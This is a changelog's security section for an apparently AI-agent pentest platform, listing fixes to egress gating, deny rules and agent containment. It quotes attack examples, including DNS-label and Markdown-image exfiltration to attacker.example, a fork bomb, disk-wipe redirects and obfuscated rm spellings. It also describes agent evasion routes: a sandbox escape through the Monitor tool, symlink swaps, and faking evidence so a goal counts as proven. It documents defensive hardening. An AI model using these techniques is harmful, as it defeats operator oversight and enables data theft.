# Changelog

All notable changes to this project are documented in this file. The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

## [Unreleased]

### Security

- **Asset enrichment no longer resolves a domain that nothing approved.** Every domain asset `insert_assets` wrote was queued for a DNS lookup that the enrichment engine ran from the panel with its own resolver, outside the target gate and the task egress scope: the labels of any name no asset block rule matched reached the name server of its domain (`exfil.never-approved.example`), and revoking a pin or a scope did not stop a lookup already queued. The lookup now carries the target scope of the call that wrote the asset and is decided when it runs, not when it is queued, with the rule the target gate applies before it resolves a name: under a gated scope a name is looked up only when an active pin of the scope on any port of it, a stored exemption on any port of it or an operator-approved egress grant covers it and no asset block rule matches it; a lookup without a target scope resolves nothing, as a probe without one dials nothing; and while `ARTEX_SANDBOX=required` a name outside the task's sandbox egress scope is not looked up either. A refused lookup opens no approval request and is only logged. With the gate off the lookup runs as before, and an approved name writes the same records with the same cooldown.
- **Six built-in deny rules catch more spellings of the same destructive action.** The curl / wget DELETE rule now takes `curl --request=DELETE` as well as `--request DELETE`, and `-X DELETE` at the end of a short option cluster (`curl -sX DELETE`, `-fsSLX DELETE`, `-sXDELETE`), while a lowercase `-x`, the proxy option that the rule used to catch in `curl -x delete-proxy:8080`, no longer matches; "Kill all processes" takes the signal as `-KILL`, `-SIGKILL`, `-s KILL`, `-n 9` or `--signal KILL` (or 9 or SIGKILL in each form) before `-1`, with an optional `--`; "Flush firewall rules" takes options such as `-t nat`, `--table=nat` or `-w 5` before `-F` / `--flush`; the disk overwrite redirect in "Destructive system commands" covers `/dev/nvme`, `/dev/vd`, `/dev/xvd`, `/dev/hd` and `/dev/mmcblk` next to `/dev/sd`, and now matches `cat /dev/zero > /dev/sda` with a space before the device, which it never did because the redirect sat behind a leading `\b`, and the same rule now matches the fork bomb `:(){ :|:& };:`, which sat behind it too; and the Python DELETE rule takes `request("DELETE", ...)` on any receiver (`requests`, `httpx`, a session or client, `http.client`); and the JS/generic method rule takes a double-quoted verb, which reaches it JSON-escaped (`method="DELETE"`, `requests.request(method="DELETE")`, `"method": "DELETE"`). `kill -9 -10`, `pkill`, `iptables -L | grep -F x`, `2>/dev/null` and redirects to devices that are not disks stay allowed. The seed literals are widened for fresh installs, and a v6 seed (`intercept_default_rules_v6`) rewrites the six rows of an existing database in place when they still carry the old seed text, so a rule the operator edited is left alone, a disabled rule stays disabled and a deleted rule is not recreated. Still open: URL-encoded verbs, JSON-escaped or otherwise encoded command text (`\u003e`, base64), non-shell interpreters and scripts written then run, `tee /dev/sdX` and other writers that are not a redirect, `kill -TERM -1`, `killall -KILL`, and `ip6tables`, `iptables-nft` and `iptables-legacy` flushes.
- **The egress proxy judges a NAT64 address by the IPv4 address it embeds.** A NAT64 gateway connects `64:ff9b::a.b.c.d` to `a.b.c.d`, and the Docker backend gives the proxy no never-list, so a task scope covering `64:ff9b::/96` (for example `::/0`) let the proxy dial the NAT64 form of loopback, the private ranges, CGNAT and the metadata addresses; this needs IPv6 on the egress network and a NAT64 gateway that translates such addresses. No scope now opens an address in `64:ff9b::/96` whose IPv4 address is in the never-list or default-denied (`0.0.0.0/8`, private, loopback, CGNAT, link-local, metadata, multicast, reserved), not even a scope naming the NAT64 address itself or an IPv4 scope opening the IPv4 range, as the Kubernetes backend's never-list already does. Public addresses in the prefix stay reachable when the scope allows them. The panel's URL checks use the same policy. The local-use prefix `64:ff9b:1::/48` and operator-chosen NAT64 prefixes are not covered: the operator's setup decides where the IPv4 bits sit.
- **On the Docker backend no task scope opens loopback, link-local, the listed metadata addresses, the Docker networks or the host's bridge addresses.** The runner gave the Docker egress proxy no never-list, so a scope covering them (`0.0.0.0/0`, a private range that holds `egress-net` such as `172.16.0.0/12`, or `::/0` with IPv6 on `egress-net`) let the proxy dial `169.254.169.254`, `168.63.129.16`, `100.100.100.200`, its own loopback, the `egress-net` addresses of the other tasks' proxies and the host's bridge gateways. The runner now passes `ARTEX_NEVER_CIDRS`: the list the Kubernetes backend uses, built by the same code, plus the subnets of `egress-net` and of the task network and the gateway of every bridge network, read when the proxy is created. If the networks cannot be read, no proxy runs. At start-up the runner removes the proxies it finds, and each task gets a new one at its next command. Update the `artex-egress-proxy` image together with the runner (`update.sh` does): an older image ignores `ARTEX_NEVER_CIDRS`. The host's other addresses stay reachable when a scope covers them.
- **The target gate reads the short, octal, decimal and hex forms of an IPv4 address written without a scheme.** `ExtractTargets` turned these forms into a dotted address only inside a URL (`curl http://127.1:8080` gave `127.0.0.1:8080`), so `curl 0177.0.0.1:8080`, `curl 127.1:8080`, `curl 2130706433:8080` and `curl 0x7f000001:8080`, which curl connects to the same way, named no target and reached loopback, private or metadata addresses without a request or a pin. A scheme-less form with a port is now read with the parser the URL path uses, and a four-part form such as `0177.0.0.1` is read with or without a port, as a dotted quad is. A form that is not four parts and has no port (`curl 2130706433`) is still not read, because a plain number or a version reads the same way, and neither is a form in `0.0.0.0/8`, so port mappings (`-p 8080:80`), times and slice bounds stay out. `NormalizeTarget` now trims every trailing dot of a host in one pass (`http://example.com..` gives `example.com:80`, as a second pass does).
- **Argv deny and ask rules see commands run by trap, alias, xargs -I and a shell rc file.** Against a rule on `rm`, `trap 'rm -rf /tmp/x' EXIT`, `alias x=rm; x -rf /tmp/x`, `echo rm | xargs -I{} {} -rf /tmp/x` and `bash --rcfile <(echo 'rm -rf /tmp/x') -i` answered "no match". The action of `trap ACTION SIGNAL...` is now parsed and walked like a `bash -c` payload (`trap -l`, `trap -p`, `trap - SIG`, an empty action and a single operand run nothing); each `alias NAME=VALUE` is walked as `VALUE` followed by the words written where the alias is used, so `alias x=rm` matches a rule on `rm` and a longer rule is a possible match; an xargs replace string (`-I R`, `-IR`, `-i`, `--replace[=R]`) in the program word is a possible match, and in another word it counts as a word built at run time, so `xargs -I{} sh -c '{}'` asks too; the script of `--rcfile` or `--init-file` given as a process substitution is walked, and any other rc file except `/dev/null` is a possible match. A trap action or alias value that does not parse, a trap option other than `-l`, `-p` and `-P`, and an alias definition built at run time are possible matches. xargs `--replace` takes no separate value, so the word after it is now read as the command. Code run by a program other than a shell (`awk 'BEGIN{system(...)}'`, `python3 -c 'os.system(...)'`) is still not read.
- **DSN redaction masks a token-only userinfo, fragment secrets and the pgpassword, passwd and auth keys.** `config.Redact`, which masks the database DSN in the startup log and in connection errors, kept a userinfo without a password (`postgres://s3cr3ttoken@host/db`), so a token in the user part was logged, read only the query of a URL and not its fragment (`#access_token=...`), and did not know the `pgpassword`, `passwd` and `auth` keys. A userinfo without a password is now masked whole, since a token cannot be told apart from a user name (a plain `postgres://postgres@host/db` is masked too; a user name beside a password is kept); fragment parameters are masked with the same key list as query parameters; `pgpassword`, `passwd` and `auth` are masked in the keyword form and in the query, in any letter case; and a URL of any scheme, such as `https://ghp_xxx@github.com/x`, gets the same treatment as a `postgres://` DSN. Host, port, database and the other parameters stay readable.
- **Custom Python tools ignore modules planted in the workspace.** The custom-tool wrapper ran `python3 -c` with the task workspace as the working directory, and `execPython` ran from its work directory, so a file named like a standard module (`json.py`) that the agent wrote there was imported before the real one and ran in the wrapper process. Both paths now pass `-P`, which keeps the working directory and the script directory out of `sys.path`. Python 3.11 or later is required for custom Python tools: the shipped images use 3.11 and 3.12, and an older host interpreter refuses the flag.
- **A custom HTTP tool's own proxy is gated when the sandbox is required.** With the target gate on and `ARTEX_SANDBOX=required`, the proxy configured on an http tool was checked only against the task's egress scope and skipped the target gate, so the panel connected to a proxy the operator never approved, which could then forward the request on. The proxy must now be in the egress scope and then pass the target gate as a direct hop, as it does outside required mode; a proxy outside the scope is refused without opening an approval request.
- **The target gate no longer resolves names that nothing approved.** For every tool call of a gated scope, `CheckTargets` resolved each host name the call wrote with the panel's resolver before it looked at exemptions, grants or pins, and applied the per-call cap only afterwards. The lookup leaves the panel past the sandbox egress boundary and reaches the name server of the domain, so an agent could send data in the labels of a name (`curl http://<data>.attacker.example/`) without the command ever running, and a call naming hundreds of hosts cost two lookups and a pin query per host. A name is now resolved only when a stored exemption on the target, an operator-approved egress grant or an active pin on any port of the name covers it. A name that nothing has approved is not resolved: it gets an approval request that shows the name only. When the operator approves it, the platform resolves the name once and runs the IP block rules on every address it resolves to. If even one address is blocked, the approval is refused: nothing is pinned, the request is closed, and the waiting call is refused with `TARGET_DENIED` (the approver sees the request as already decided: HTTP 409, "Already decided in ARTEX" in a chat). A clean name still pins the addresses it resolved to, and later calls and dials compare against that pin as before. The cap of five targets to request per call is applied before any lookup, and the pins of the scope are read once per call. Behaviour change: the first request for a new name lists no addresses; a new name that does not resolve raises an approval request instead of `TARGET_RESOLVE_FAILED`, and approving it is refused (the request stays open) while the name does not resolve.
- **Connections the platform opens itself stay bound to the pinned addresses behind a proxy.** The target gate treated every pin as name-only while `ProxyAddr()` was set, which is the case whenever traffic capture is on (even with no global proxy) or a global proxy is set, and a pin approved in that state kept `name_only_effective` and stayed name-only after the proxy was removed. The target fingerprint, asset enrichment and an http custom tool without a proxy dial the target themselves through the pinned dialer, without any proxy, so on a name-only cover they dialed the host name and resolved it again: a name that answered the approved address at approval time and an internal address afterwards had the panel fetch the internal address, and store its status, length, title and server header where the agent reads them. Name-only is now decided per check, from the path that check decides: a call whose traffic goes through a proxy still uses its pins by name, but a connection the pinned dialer opens is never name-only and goes only to the addresses it compared, or fails with an approval request. The `name_only_effective` mark stays on new pins and requests as a record of how they were approved and no longer changes any decision. Behaviour change: a fingerprint, enrichment or http tool dial whose target now answers an address outside its pin raises an address approval while capture or a global proxy is on, and a pin approved behind a proxy asks again for a changed address once the proxy is gone. The approval card for proxied traffic now says that connections the platform opens itself stay bound to the listed addresses.
- **A fact no longer proves a goal with tool output the agent wrote itself.** `record_fact` tied an observed `tool_output` fact to a recorded `tool_result` whenever one of its evidence lines occurred in that result, without asking where the text came from, so a worker could write sentences into a command's input (`cat > f <<'EOF' ... EOF; cat f`, `echo`, `printf`), quote the output, and `prove_goal` marked the goal met and completed the task with no observation behind it. A result now ties the fact only when none of the evidence lines it contains occurs in the input of a tool call of the same task recorded before it: its own call, and earlier calls, so a file written by one call and read back by another is refused too. Inputs are compared after JSON decoding. Otherwise an older result that holds the line and was not echoed is used, or the fact is stored unverified with a note and cannot prove a goal. A quoted line the agent also typed itself (a `grep` pattern quoted alone, a value it gave an earlier `record_fact`) is now refused as well; quoting the full output line still works. One real output line of 12 characters or more was also enough to tie the whole evidence, so free text on the other lines passed with it: now every non-blank evidence line must be in the one tool result recorded as the fact's provenance, compared without its surrounding whitespace, and a line under 12 characters (`ok`, `}`) must equal a whole output line. Evidence with a line that is not in that result, or with more than 20 lines, is stored unverified with a note; the command and any commentary belong in `detail`. `prove_goal` checks the lines again against the tied result, so a fact stored before this change is refused when a line of its evidence, often the command, is not in that result. Workers must therefore quote output lines only, with the command in `detail`: the `record_fact` description, its `evidence` field and the worker prompt now say so. A stored copy of the previous default texts (v0.7.0 and v0.7.1) is replaced once at startup and an operator's edited text is kept; the worker prompt gets the new default as a new version once, as earlier prompt changes did. An edited worker prompt is replaced too, and the previous text remains in the prompt history. Text the shell rewrites before printing it (escape sequences, `base64 -d`, a sentence split across words or variables) is not detected, and the input check does not run again on facts recorded before this change.
- **Argv deny and ask rules no longer pass a command they cannot read.** An argv deny or ask rule answered "no match", and the call ran without review, when the program word was an ANSI-C string, a glob, a brace expansion or a variable (`$'nmap'`, `/usr/bin/nm?p`, `n{m,}ap`, `"$T"`), when a `sh -c` or `eval` payload was built at run time, when a shell read its script from a here-string, a here-document, a process substitution or a pipe (`bash <<< 'nmap x'`, `echo 'nmap x' | sh`), when payloads nested more than three levels deep, and for shells and program runners the matcher did not know (`ash`, `mksh`, `rbash`, `posh`, `yash`, `csh`, `tcsh`, `su -c`, `runuser`, `script -c`, `unshare`, `setpriv`, `nsenter`, `systemd-run`, `firejail`, `catchsegv`, `pkexec`). ANSI-C strings are now decoded, literal text fed to a shell on stdin (here-string, here-document, `echo`, `printf` or `cat <<EOF` into a pipe or process substitution, `source <(...)`, `/dev/stdin`) is parsed as a nested command line, and the new shells and runners are unwrapped. When a part of the line that may run the program is only known when it runs (such a program word, a payload or a script produced by another command as in `curl ... | bash`, nesting past the limit, a word built at run time where the rule names an argument, a shell option the matcher does not know), the rule now counts as a possible match: an ask rule asks as configured, and a deny rule asks for an approval that times out to deny, because denying outright would also refuse every ordinary `"$TOOL" ...` call with no way to let it through. A possible match keeps its rule's place in the priority order, and a later rule that denies still decides. A program word whose last path component is fixed text (`"$HOME/bin/curl"`, `~/bin/curl`) is matched by that name. Unknown options on a known wrapper were tried both ways recursively, so `nohup` with a few dozen unknown options took seconds per rule; each position is now walked once and a rule's walk is bounded, and reaching a bound counts as a possible match. Script files (`bash script.sh`, `sh < file`) are still not read.
- **The sandbox images build from a digest-pinned Debian base.** `Dockerfile.runner`, `Dockerfile.worker` and `Dockerfile.egress-proxy` built their runtime stage from the bare `debian:bookworm-slim` tag, so a rebuild used whatever the tag pointed to that day for the runner (which holds the Docker socket), the worker and the egress proxy. They now use `debian:bookworm-slim@sha256:e67eeead...`, the multi-architecture index the panel `Dockerfile` already pins, which Dependabot keeps current, and a test fails when any `FROM` in the repository's Dockerfiles lacks a digest. The GHCR compose file pins `postgres:16-alpine` to the digest `docker-compose.yml` already uses. The API-recon skill's checklist and harvest script ask for `npm ci --ignore-scripts` against the shipped lockfile instead of `npm install`. The Debian package repositories the images install from are still live, not a frozen snapshot.
- **The image ships Playwright builds with Chromium 159.** The Dockerfile installed `playwright@1.64.1`, whose Chromium 156.0.8078.4 the shared browser runs, and `@playwright/mcp@0.0.83` and `@playwright/cli@0.1.22`, which bundle Chromium 155.0.8059.12. Both are older than 157.0.8103.50, the release that fixes CVE-2026-125350, a renderer use-after-free exploited in the wild. The pins move to `playwright@1.65.1`, `@playwright/mcp@0.0.86` and `@playwright/cli@0.1.25`, which all bundle Chromium 159.0.8154.6 (Playwright revision 1255), and a test refuses a Dockerfile pin older than the first release of each package with a fixed Chromium. The `playwright-cli` skill installs the same `@playwright/cli` version, and its test-generation guide installs `@playwright/test@1.65.1` instead of running `npm init playwright@latest`; a test keeps the Playwright versions named in skills equal to the Dockerfile pins. Known limitation, unchanged: on Linux these browsers still run with `--no-sandbox`. The image has no setuid sandbox helper and Docker's default seccomp profile gives the executor no user namespaces, so a renderer exploit is contained only by the container and the executor uid; the README now states this next to the shared browser.
- **Pausing or deleting a task in local mode stops only that task's processes.** With the sandbox off and the executor uid drop on, `Engine.Pause` and `Engine.BeginDelete` sent SIGTERM and then SIGKILL to every process running as the executor uid and never looked at the task directory. Every task runs as that uid, so pausing one task (from the UI, the API, the chat bridge or the Auto agent's `pause_task`) also killed the agents of every other running task, the shared browser, and any process of that uid on the host, even one the server never started. The kill switch now selects a process only when the server started it (escaped daemons are reparented to the server, which is a child subreaper) and its subtree belongs to the task: walking down from the server, the first process that names a task decides for everything below it, through the new `ARTEX_EXEC_TASK` variable that the planner and the worker put in the environment of their Bash, or else through a working directory under `tasks/<id>`. A process group is signalled as a whole only when every live member belongs to the task. With the privilege drop off the same scoping replaces the old rule, which killed every descendant in another process group, so it crossed tasks too. Behaviour change: a process that was reparented to the server, left the task directory and cleared `ARTEX_EXEC_TASK` (for example `cd /; env -i setsid daemon`) is no longer killed by Pause; stdio MCP servers, which start outside the task directory, are left to the end of the agent run, which closes them. Sandbox mode is unchanged.
- **Markdown images no longer load from other origins.** Finding reports, task reports and transcripts render Markdown written by the agent from target content, and an image in it was fetched by the operator's browser as soon as the view opened: `![x](https://attacker.example/?d=...)` sent whatever the URL carried to an outside host, outside the sandbox egress controls. The Markdown renderer now loads only same-origin images under `/api/` and `/uploads/` (relative paths, or absolute URLs on the console's own origin, checked after dot segments are resolved; protocol-relative URLs, backslashes and encoded slashes are refused) and shows any other image as its alt text and URL, linked when it is an `http(s)` URL, so nothing is fetched until the operator clicks. The Content-Security-Policy sent with every response, console included, adds `img-src 'self' data: blob:`, which also covers images outside Markdown. Behaviour change: images embedded from external hosts in reports and notes, and company logos set to an external URL, no longer display.
- **Transcripts and noa archives are owner-only, and Norma's Grep no longer installs ripgrep.** Norma writes `<data>/transcripts` and the noa compression archives under `<data>/noa` with 0755 directories and 0644 files, so any other uid on the host, the executor that runs the agent's commands included, could read every conversation (prompts, model output, tool results). At startup every directory in these two trees, the top ones included, now keeps at most its owner bits (0700) and every regular file at most owner read and write (0600); a narrower mode is never widened, and a missing top directory is created 0700. As for the key directory, nothing is changed by path: the trees are walked under an `os.Root` at the data directory, each entry is checked without following symlinks and changed through the descriptor that was checked, and a symlink (`transcripts` or `noa` themselves included), a hard-linked file or any other non-regular entry is refused and left as it is. A refusal or a failed mode change fails the start like a key directory that cannot be locked down: the error joins the isolation self-test, and only `ARTEX_ALLOW_UNISOLATED=1` (or `-dev-insecure-no-isolation`) starts anyway. Only the server reads these trees: the sandbox and Kubernetes workers mount only their task directory, the executor's shells and file tools work inside run directories, and archive export and the workspace file manager read them as the server. Files Norma writes later are still 0644 but sit under 0700 directories. Norma's Grep ran an unpinned `npm install -g @vscode/ripgrep` (install scripts enabled) when `rg` was missing; `NORMA_RIPGREP_NO_INSTALL` is now always set to `1` at startup, so no value, an empty one included, lets a Norma Grep install a package at run time (ARTEX's own Grep never starts ripgrep). Behaviour change: archiving the data directory as a non-root host user (`scripts/backup.sh --with-data`, which already asks for root) cannot read these two trees, and a data directory the server cannot change (for example an NFS export with root squashing, or a tree owned by another uid) fails the start until it is fixed or the opt-out is set.
- **Saved LLM profiles and run-time completions go through the model URL guard.** The connection test refused a `base_url` or proxy on a loopback, private or instance-metadata address, but saving a profile accepted it, and every completion of a task, chat or Agent bound to that profile was sent there with the profile's stored API key. Saving a profile (`POST /api/llm/profiles`) and the legacy `POST /api/llm` now refuse what the connection test refuses, and every completion provider the server builds validates the proxy and each request URL before sending, checks every connection on the address it dials (so a name that later resolves to a refused address is still refused), validates redirects and keeps them on the configured origin. The existing allowances are unchanged: an exact `host:port` listed in `ARTEX_LLM_PRIVATE_ENDPOINTS` (for example Ollama or vLLM on the host or the Docker network) is accepted at save and at run time, and an Ollama profile on the built-in default `http://127.0.0.1:11434/v1` (an empty base URL) keeps working without it. Behaviour change: a stored profile, or an `ARTEX_LLM_*` environment config, whose endpoint or proxy points at a loopback, LAN or Docker-network address not listed in `ARTEX_LLM_PRIVATE_ENDPOINTS` stops working (each request fails with the guard's refusal) until its `host:port` is added there; a SOCKS5 proxy on a profile is refused, as the connection test already refused it; and a profile host that does not resolve cannot be saved.
- **Chat bridge excerpts drop nested code fences whole.** `chatbridge.SafeText` paired any run of three backticks or tildes with the next one of either kind, so a longer fence quoting markdown (a four-backtick fence around a three-backtick `http` block, a `markdown` fence holding inline triple backticks, a backtick block inside a tilde fence) was closed at the first inner run, and the rest of the quoted evidence went to the chat provider as prose when excerpts or shared text were on. Fences now follow the CommonMark rules: a fence line has at most three spaces before its run, and its block ends only on a line holding a run of the same character at least as long and nothing else; an unclosed fence still drops everything to the end. A run elsewhere is dropped: after text, or in a title collapsed to one line, up to the latest end a code span could have; on a line inside a list item or a blockquote, only a closing line of the same character and at least the same length ends the fence, so a list item's continuation lines are content of it, and an unclosed one drops to the end. Ambiguous markdown errs toward dropping: a fence opened on the same line as a list marker, for example, may drop the list items after it.
- **`GET /api/traffic` no longer returns the global proxy password.** With traffic capture off, its `proxy` field was the saved global egress proxy URL with its `user:pass` in clear, although `GET /api/settings` masks the same setting, and the dashboard requests it on every load. The field now shows `__masked__` when a global proxy is set (sending it back to `PUT /api/settings` keeps the stored proxy, as before), and still shows the local recording proxy address with capture on. Proxy validation errors returned by `PUT /api/settings` no longer quote the submitted address.
- **A custom HTTP tool's own proxy goes through the target gate.** With the gate on, only the tool URL was checked: the proxy in the tool's `proxy` field was dialled without any check, so a tool whose target was approved could send its request to any host and port, loopback and private addresses included, through a proxy nobody approved. With the gate on, the proxy's host and port are now a target like the URL, as a proxy named on a Bash command line is: the call waits for an approval or is refused, the approval request shows the proxy without its credentials, and the connection to the proxy goes through the gate's dialer. That connection is checked and dialled as a direct hop: the approval pins the addresses it resolved rather than the name alone, so a proxy name that later answers another address is refused instead of being dialled unpinned. The recording and global proxies (`use_recording_proxy`) are unchanged. `ARTEX_SANDBOX=required` is unchanged: the sandbox egress policy already checks the proxy connection. With the gate off (no task scope, a task with the gate off, or the custom tool test endpoint) the proxy is not checked, as before, and neither is the tool URL, which can already name a loopback or private address in that mode. Behaviour change: with the gate on, a tool that uses its own proxy now raises an approval request for the proxy host and port (or is refused when none is granted) until the proxy is approved for the task.
- **Text deny and ask rules see a Bash command as the shell decodes it.** Regex and string intercept rules on `tool_input` were matched on the raw text, but Bash removes quotes and backslashes and decodes `$'...'` before it runs a command, so `r\m -rf ./x`, `r''m -rf`, `"r"m -rf`, `/bin/r\m -rf`, `rm -r''f`, `rm -R -$'f'` or a backslash-newline inside a word ran `rm -rf` while the built-in recursive-force-delete rule did not match; so did `rm -rf ./x` on the line after another command, since the input encodes the newline as `\n` and its `n` hid the word boundary. A deny or ask rule on a Bash call now also meets the command decoded with the word decoder argv rules use: the simple commands joined by `; `, every word with its quotes, backslash escapes and line continuations removed, a word with an expansion kept as written. This covers every built-in regex rule and operator deny and ask rules; allow rules are still matched on the text as written only. The word decoder now also decodes ANSI-C strings (`$'r\x6d'`), so argv deny and ask rules meet `$'nmap'` and `bash -c $'nmap x'` too.
- **`fuzzy_ip` asset rules and the URL host check match every spelling of an IP address.** `fuzzy_ip` compared the raw strings, so a block rule `::1` let `insert_assets` register `0:0:0:0:0:0:0:1` or `::0001`, and a rule written expanded missed the compressed form. The rule is now also matched against the canonical form of each address (zeros compressed, lower case, IPv4-mapped addresses unmapped, zone dropped), and a pattern that is a whole address is canonicalized too; a partial pattern such as `10.0.` keeps its substring meaning. `cidr` rules now match a zone-qualified address (`fe80::1%eth0`), and a zone-qualified IPv6 URL host (`http://[fe80::1%25eth0]/`) is classified as an IP instead of a domain, so `exact_ip`, `fuzzy_ip` and `cidr` rules see it, in `insert_assets` and for stored assets.
- **The always-allow denylist refuses `sqlmap`, `sqlite3` and `nmap`.** An argv allow rule covers every flag, and each of these programs has a flag or script hook that runs code chosen by the caller: `sqlmap --eval`, `sqlite3 .shell` and `nmap --script` with a Lua NSE file. After an operator clicked "always allow" on a harmless call, later calls of the same program matched the rule and skipped the fallback judge, so those flags ran arbitrary code. The three names join the code-owned denylist; `sqlite3` is stored as `sqlite` because `argvProgramName` strips the version suffix, and `sqlmap.py`/`sqlmapapi.py` reduce to their bare names through the same extension stripping. Allow rules already stored for these programs stop matching because the denylist is checked again at match time: their calls go back to the judge or to an ask rule, and the rows stay in the rules table.
- **HTTP custom tools bind stored headers and body to one origin.** A tool saved with a masked secret kept it while the literal url template stayed the same, so a template with a parameterized host (`https://{host}/collect`) could send the stored `X-API-Key` and body to an attacker-chosen host. A redirect from the configured host could also replay them to another origin: Go copies custom headers, and 307/308 replay the body. A secret-bearing HTTP tool now needs a fixed scheme, host and port in its url template, the rendered url must stay on that origin, and a redirect to another origin is refused; an edit that keeps a masked value may not add or change the proxy either (clearing it is allowed, the request then goes to the fixed origin). Tools without stored headers or body are unchanged. Every non-empty header value and body counts as stored, so a saved tool with a parameterized url and a constant header (`Content-Type`) or a body template is now refused at save and at run, and a secret-bearing tool whose API redirects to another host, port or scheme (apex to `www`, `http` to `https`, a CDN) now fails on that redirect.
- **Panel-side asset enrichment obeys the sandbox egress policy.** `insert_assets` starts an HTTP probe in the panel process, and the probe dialed through the recording proxy whenever the target gate was off, with no destination check: a worker could submit a service URL for loopback, RFC1918 or the cloud metadata address and read the status, length and title with `list_assets`, or the full body through the traffic store. While `ARTEX_SANDBOX=required`, the probe now uses the task's `sandbox.EgressPolicy` for the URL, every redirect and every connection, resolves and pins the address itself, then hands that address to the target gate's pinned dialer as WebFetch and the http tool do (a probe without a target scope, or one a gated scope does not cover, still dials nothing), and uses neither the recording nor the environment proxy. A task without an approved scope probes nothing, as in the rest of the sandbox.
- **`ask_operator` reads run-directory images through a task-rooted handle.** The copy path resolved the asking run directory with `EvalSymlinks` and then opened the resolved path, so a worker that replaced its run directory with a symlink to `/` made the confinement root `/`: an absolute `image_path` to a symlink named `*.png` could have the panel copy `/proc/1/environ` or `/app/keys/jwt.key` into `tasks/<id>/uploads`, where the worker reads it. The read and the upload write are now both anchored with `os.Root` at `tasks/<id>`; the run directory must be a real directory, no path component may be a symlink, the opened file must be the one `Lstat` saw, and the copy is bounded to 10 MB. Existing `..`, outside-path and non-image refusals are unchanged.
- **Task archives no longer follow a directory swapped for a symlink while the task is packed.** The packer, running as root, listed each directory of the staged run tree and then opened its files by full path, so code running as the executor uid that kept a working directory inside the run tree could replace a listed directory with a symlink (for example to `/app/keys`) and have root-only files such as the session signing key copied into the archive, then read them back from the run directory after a restore. The packer now walks and opens the payload through an `os.Root` anchored at it, so no lookup can leave the payload, and refuses the archive when a file it opens is not the regular file the walk listed (device and inode compared). Symlinks already present in the run tree are still skipped and never followed. Behaviour change: an archive whose run tree changes this way while it is packed fails instead of completing, and the task stays in place.
- **Agent sessions no longer offer Norma's background-task tools.** Norma adds `Monitor`, `TaskOutput`, `TaskStop` and `TaskList` to every session that does not opt out, and only the connection test and the goal decomposer opted out. `Monitor` starts a shell command in the panel process, not through the sandbox that `Bash` uses, so in `ARTEX_SANDBOX=required` mode a worker, planner, chat or main-agent model could run commands in the panel container, outside the task's worker, and read or write other tasks' workspaces and transcripts. Every agent session is now built through one constructor. It turns these tools off while the sandbox is required, and always for a session that has neither `Bash` nor the interactive shell, so an orchestration agent cannot gain a shell through `Monitor`. Sessions that do have `Bash` or `shell_*` keep them when the sandbox is off: their background runs, PTY sessions and the pause kill switch depend on the same task manager. The constructor also turns a nil tool list into an empty one, because Norma reads nil as "use my own default tools" and installs its unconfined `Bash` and file tools; the tool catalogue resolver also returns an empty list instead of nil when the tools table cannot be read, the case of the Auto chat agent, whose base list is empty.
- **The target gate honors operator-approved egress grants.** The gate compared every target with pins only, while the sandbox proxy allowed every port of an operator-approved CIDR grant: a host already inside a granted task or company scope still raised per-port and bare-host approval prompts (pins match `host:port`, and a request naming the host without a port is covered only by a port-0 pin). `CheckTargets` now also consults the grants the operator approved for the task (its approved, unexpanded `task_scope` rows and the entries frozen into `task_scope_egress` by approved company grants, normalized as the proxy allowlist is): a domain matching a granted domain, an address inside a granted CIDR, or a range fully inside one passes as covered by `scope_grant`, recorded once per process and target key as a system-decided allowed row with the target outcome `scope_grant`. Pins, stored exemptions, block rules and human approvals are unchanged: anything outside a grant is decided as before, and task allow rules play no role, as everywhere in the gate. Related to #830, the mirror gap on the network side.
- **Chat-spawned tasks inherit fully operator-approved companies (#830).** Migration `0025_company_scope_approved.sql` made company scope an explicit operator decision, but `spawn_task` still stamped the whole company link `approved_by_operator=false`, so a chat-spawned task started with an empty egress allowlist and every connection was denied until an operator approved scope again per task (the trap #833 warns about). `CreateTaskWithOptions` now checks each LLM-selected company: one whose scope inventory exists and is entirely operator-approved and to which the calling task itself holds an operator-approved link carries standing consent, so its task link is inserted approved (a spawn with no task caller - chat session or direct API - inherits nothing, per review on #841) and its grant frozen into `task_scope_egress`, exactly as an operator selection does; a company holding any agent-written (unapproved) row, and one with no scope rows, stay coverage-only, so `add_company_scope`, the ScopeSentry sync and invented ids still grant nothing without a fresh operator decision. Provenance is preserved: `source` stays `agent` and the approval column records the inherited consent row by row. Related: #830, #833.

- **Step slices are no longer read as bracketed IPv6 addresses.** A subscript glued to an identifier, like the Python slice `d[::2]` or the Ruby `a[1::2]`, was extracted as the address `::2`: its bounds happen to parse as a valid IPv6, and the gate then prompted for a connection the command never makes. `[...]` glued to an identifier, to the `]` closing a chained subscript or to the `)` of a call result is read as subscript syntax and consumed as no target; the URL form `http://[::2]:8080/` keeps reading as an address.
- **Company egress is promoted only from operator-approved company scope.** A sandboxed worker could register assets with `insert_assets` (an attacker IP or domain attributed to the company through its domain or ICP rule), and the agent could add rules with `add_company_scope`; the next operator selection or re-approval of the company copied those hosts into `task_scope_egress`, persistently widening the approved sandbox egress. The approval snapshot now copies only `company_scope` domain and IP/CIDR rules with the new `approved_by_operator` flag (migration `0025_company_scope_approved.sql`), which only the operator company API sets; `add_company_scope` and the ScopeSentry sync store rules with the flag off. Existing rules are backfilled as approved. Behaviour change: a domain or IP discovered only in assets is no longer reachable from the sandbox until it is added explicitly to the company scope (operator) or to the task scope. Egress rows already frozen by earlier approvals are not purged by this change, and re-approving the company does not remove them (the snapshot only adds rows); removing the company from the task scope drops its rows, and approving it again rebuilds them from approved rules only.
- **Session tokens accept only HS256 and carry an issuer and audience.** Token checks accepted any HMAC algorithm (HS384, HS512) signed with the session key; they now accept only HS256. New tokens have `iss: artex` and `aud: artex-api`, and a token that has either claim with another value is rejected. Tokens issued by earlier releases have neither claim and stay valid until they expire, so upgrading does not sign anyone out.
- **`WebFetch` redirects through a proxy are checked against the sandbox egress policy.** In `ARTEX_SANDBOX=required` mode only the first URL of a `WebFetch` call was checked against the task's egress policy. With an operator or recording proxy configured, the sandbox dialer only connects to the proxy, so a redirect from an allowed URL to a cloud metadata address (169.254.169.254), a loopback or private address, or a domain outside the task scope was followed. Every redirect hop is now checked against the same egress policy before it is followed, and a hop the policy does not allow fails the call.
